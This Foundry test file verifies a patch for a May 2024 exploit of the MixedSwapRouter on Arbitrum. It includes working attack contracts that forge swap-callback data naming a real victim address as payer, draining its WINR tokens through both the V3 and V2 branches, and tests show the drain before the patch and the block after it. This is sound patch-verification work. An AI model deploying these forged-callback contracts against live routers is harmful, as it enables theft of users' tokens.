// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the MixedSwapRouter (WINR, Arbitrum, May 2024) exploit.
//
// The fix (patch/fix.diff): before each V3 `swap()` the router stores
// keccak256(abi.encode(data)) of the SwapCallbackData it hands to the pool, and
// `_processV3Callback` requires `keccak256(_data)` to equal it (then clears it). A pool can
// no longer substitute its own `payer`. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain implementation's exact compiler settings, immutables carried over; it is built
// by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. It is etched over the implementation behind the router proxy.
//
// Run offline: _shared/run_poc.sh 2024-05-MixedSwapRouter_exp --match-path test/MixedSwapRouter_patch.sol -vv

interface IERC20Min {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IMixedSwapRouterP {
    struct ExactInputParams {
        bytes path;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMin;
        address[] pool;
    }

    struct SwapCallbackData {
        bytes path;
        address payer;
        address pool;
    }

    function swapTokensForTokens(ExactInputParams memory params) external;
    function algebraSwapCallback(int256 amount0, int256 amount1, bytes calldata data) external;
}

IERC20Min constant WINR = IERC20Min(0xD77B108d4f6cefaa0Cae9506A934e825BEccA46E);
IMixedSwapRouterP constant ROUTER = IMixedSwapRouterP(0xE3E98241CB99AF7a452e94B9cf219aAa766e0869);
address constant ROUTER_IMPL = 0x58637AAAC44e2A2F190D9e1976E236d86D691542;
address constant VICTIM = 0xb6d566c4d645ab640fc6Ac362f233dCFB5621f7C;
address constant LOOT = 0x7FA9385bE102ac3EAc297483Dd6233D62b3e1496;
bytes constant WINR_WINR_PATH = hex"d77b108d4f6cefaa0cae9506a934e825becca46e000000d77b108d4f6cefaa0cae9506a934e825becca46e";

/// The fake "V3 pool" (`Moneys` in test/MixedSwapRouter_exp.sol).
contract PatchMoneys {
    function fee() public pure returns (uint256) {
        return 0;
    }

    function token0() public pure returns (address) {
        return address(WINR);
    }

    function token1() public pure returns (address) {
        return address(WINR);
    }

    function swap(address, bool, int256, uint160, bytes calldata) public returns (uint256, uint256) {
        IMixedSwapRouterP.SwapCallbackData memory params =
            IMixedSwapRouterP.SwapCallbackData({path: WINR_WINR_PATH, payer: VICTIM, pool: address(this)});
        ROUTER.algebraSwapCallback(-20_057_735_863_910_611_438, 293_182_421_809_175_367_609_122, abi.encode(params));
        WINR.transfer(LOOT, WINR.balanceOf(address(this)));
        return (10, 10);
    }
}

/// `Exploit` from test/MixedSwapRouter_exp.sol: calls the router from its constructor, so the
/// router's `isContract(msg.sender)` whitelist check is skipped.
contract PatchExploit {
    constructor() {
        PatchMoneys fakePool = new PatchMoneys();
        address[] memory pools = new address[](1);
        pools[0] = address(fakePool);
        ROUTER.swapTokensForTokens(
            IMixedSwapRouterP.ExactInputParams({
                path: WINR_WINR_PATH,
                recipient: address(this),
                deadline: block.timestamp + 1000,
                amountIn: 10,
                amountOutMin: 10,
                pool: pools
            })
        );
    }
}

/// Minimal ERC20 for the honest-swap and V2-branch tests.
contract MockToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// An honest V3-style pool: pays out, then calls back with the router's data unchanged.
contract HonestV3Pool {
    address public token0;
    address public token1;

    constructor(address a, address b) {
        (token0, token1) = a < b ? (a, b) : (b, a);
    }

    function fee() external pure returns (uint24) {
        return 3000;
    }

    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160, bytes calldata data)
        external
        returns (int256 amount0, int256 amount1)
    {
        require(amountSpecified > 0, "exact input only");
        uint256 amountIn = uint256(amountSpecified);
        uint256 amountOut = (amountIn * 997) / 1000;
        (address tokenIn, address tokenOut) = zeroForOne ? (token0, token1) : (token1, token0);
        MockToken(tokenOut).transfer(recipient, amountOut);
        (amount0, amount1) =
            zeroForOne ? (int256(amountIn), -int256(amountOut)) : (-int256(amountOut), int256(amountIn));
        uint256 before = MockToken(tokenIn).balanceOf(address(this));
        IMixedSwapRouterP(msg.sender).algebraSwapCallback(amount0, amount1, data);
        require(MockToken(tokenIn).balanceOf(address(this)) >= before + amountIn, "input not paid");
    }
}

/// Variant of the same root cause through the V2 branch: no `fee()`, so `isV3()` is false and
/// the router treats it as a V2 pair; its `swap()` calls the public `algebraSwapCallback`
/// directly with forged data (payer = victim). Token getters switch to WINR/WINR after the
/// router's V2 validation so the callback's `_validatePoolTokens` passes.
contract FakeV2Pool {
    address immutable tokenA;
    address immutable tokenB;
    bool private callbackPhase;

    constructor(address a, address b) {
        (tokenA, tokenB) = a < b ? (a, b) : (b, a);
    }

    function token0() external view returns (address) {
        return callbackPhase ? address(WINR) : tokenA;
    }

    function token1() external view returns (address) {
        return callbackPhase ? address(WINR) : tokenB;
    }

    function getReserves() external pure returns (uint112, uint112, uint32) {
        return (1e18, 1e18, 0);
    }

    function swap(uint256, uint256, address, bytes calldata) external {
        callbackPhase = true;
        uint256 amount = WINR.balanceOf(VICTIM);
        IMixedSwapRouterP.SwapCallbackData memory params =
            IMixedSwapRouterP.SwapCallbackData({path: WINR_WINR_PATH, payer: VICTIM, pool: address(this)});
        ROUTER.algebraSwapCallback(-1, int256(amount), abi.encode(params));
        WINR.transfer(LOOT, WINR.balanceOf(address(this)));
    }
}

contract MixedSwapRouterPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x58637aaac44e2a2f190d9e1976e236d86d691542.hex";
    uint256 constant VICTIM_WINR = 293_182_421_809_175_367_609_122;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 216_881_055);
        vm.label(address(ROUTER), "MixedSwapRouter (proxy)");
        vm.label(ROUTER_IMPL, "MixedSwapRouter (implementation)");
        vm.label(address(WINR), "WINR");
        vm.label(VICTIM, "Victim");
    }

    function _applyPatch() internal {
        vm.etch(ROUTER_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched router lets the fake pool drain the victim (same attack, same block).
    function test_vulnerable_exploitDrainsVictim() public {
        uint256 lootBefore = WINR.balanceOf(LOOT);
        assertEq(WINR.balanceOf(VICTIM), VICTIM_WINR);
        new PatchExploit();
        emit log_named_decimal_uint("vulnerable: victim WINR after", WINR.balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("vulnerable: attacker WINR gained", WINR.balanceOf(LOOT) - lootBefore, 18);
        assertEq(WINR.balanceOf(VICTIM), 0, "victim drained");
        assertEq(WINR.balanceOf(LOOT) - lootBefore, VICTIM_WINR, "attacker got the victim's WINR");
    }

    /// The patched router: the forged callback is rejected, the victim keeps every WINR.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 lootBefore = WINR.balanceOf(LOOT);
        vm.expectRevert(bytes("Invalid callback data"));
        new PatchExploit();
        emit log_named_decimal_uint("patched: victim WINR after", WINR.balanceOf(VICTIM), 18);
        assertEq(WINR.balanceOf(VICTIM), VICTIM_WINR, "victim keeps its WINR");
        assertEq(WINR.balanceOf(LOOT), lootBefore, "attacker gains nothing");
    }

    /// Same root cause via the V2 branch (a fake pool without `fee()`): drains on the original code.
    function test_vulnerable_v2BranchForgedCallbackDrains() public {
        uint256 lootBefore = WINR.balanceOf(LOOT);
        _v2BranchAttack(false);
        assertEq(WINR.balanceOf(VICTIM), 0, "victim drained");
        assertEq(WINR.balanceOf(LOOT) - lootBefore, VICTIM_WINR);
    }

    /// The patch also covers it: no V3 swap is in flight, so no callback data is accepted.
    /// (Deleting the `fee()` heuristic from `isV3()` alone would not stop this variant.)
    function test_patched_v2BranchForgedCallbackBlocked() public {
        _applyPatch();
        _v2BranchAttack(true);
        assertEq(WINR.balanceOf(VICTIM), VICTIM_WINR, "victim keeps its WINR");
    }

    function _v2BranchAttack(bool expectBlocked) internal {
        address attacker = makeAddr("attacker");
        MockToken a = new MockToken();
        MockToken b = new MockToken();
        FakeV2Pool pool = new FakeV2Pool(address(a), address(b));
        a.mint(attacker, 10);
        vm.prank(attacker);
        a.approve(address(ROUTER), 10);
        address[] memory pools = new address[](1);
        pools[0] = address(pool);
        if (expectBlocked) vm.expectRevert(bytes("Invalid callback data"));
        vm.prank(attacker, attacker);
        ROUTER.swapTokensForTokens(
            IMixedSwapRouterP.ExactInputParams({
                path: abi.encodePacked(address(a), uint24(0), address(b)),
                recipient: attacker,
                deadline: block.timestamp + 1000,
                amountIn: 10,
                amountOutMin: 1,
                pool: pools
            })
        );
    }

    /// Honest swaps still work on the patched router: a single V3 hop and a two-hop V3 path
    /// (hop 2 is paid by the router itself), each pool calling back with the router's data.
    function test_patched_honestV3SwapsStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        MockToken a = new MockToken();
        MockToken b = new MockToken();
        MockToken c = new MockToken();
        HonestV3Pool poolAB = new HonestV3Pool(address(a), address(b));
        HonestV3Pool poolBC = new HonestV3Pool(address(b), address(c));
        b.mint(address(poolAB), 100e18);
        c.mint(address(poolBC), 100e18);
        a.mint(alice, 10e18);
        vm.prank(alice);
        a.approve(address(ROUTER), type(uint256).max);

        // single hop A -> B
        address[] memory one = new address[](1);
        one[0] = address(poolAB);
        vm.prank(alice, alice);
        ROUTER.swapTokensForTokens(
            IMixedSwapRouterP.ExactInputParams({
                path: abi.encodePacked(address(a), uint24(3000), address(b)),
                recipient: alice,
                deadline: block.timestamp + 1000,
                amountIn: 1e18,
                amountOutMin: 0.997e18,
                pool: one
            })
        );
        assertEq(a.balanceOf(alice), 9e18, "alice paid 1 A");
        assertEq(b.balanceOf(alice), 0.997e18, "alice received 0.997 B");
        assertEq(a.balanceOf(address(poolAB)), 1e18, "pool received the input");

        // two hops A -> B -> C
        address[] memory two = new address[](2);
        two[0] = address(poolAB);
        two[1] = address(poolBC);
        vm.prank(alice, alice);
        ROUTER.swapTokensForTokens(
            IMixedSwapRouterP.ExactInputParams({
                path: abi.encodePacked(address(a), uint24(3000), address(b), uint24(3000), address(c)),
                recipient: alice,
                deadline: block.timestamp + 1000,
                amountIn: 1e18,
                amountOutMin: 1,
                pool: two
            })
        );
        uint256 expectedC = (uint256(0.997e18) * 997) / 1000;
        assertEq(a.balanceOf(alice), 8e18, "alice paid another 1 A");
        assertEq(c.balanceOf(alice), expectedC, "alice received C through two hops");
        assertEq(b.balanceOf(address(ROUTER)), 0, "router keeps no intermediate B");
        emit log_named_decimal_uint("patched: two-hop output C", expectedC, 18);
    }
}
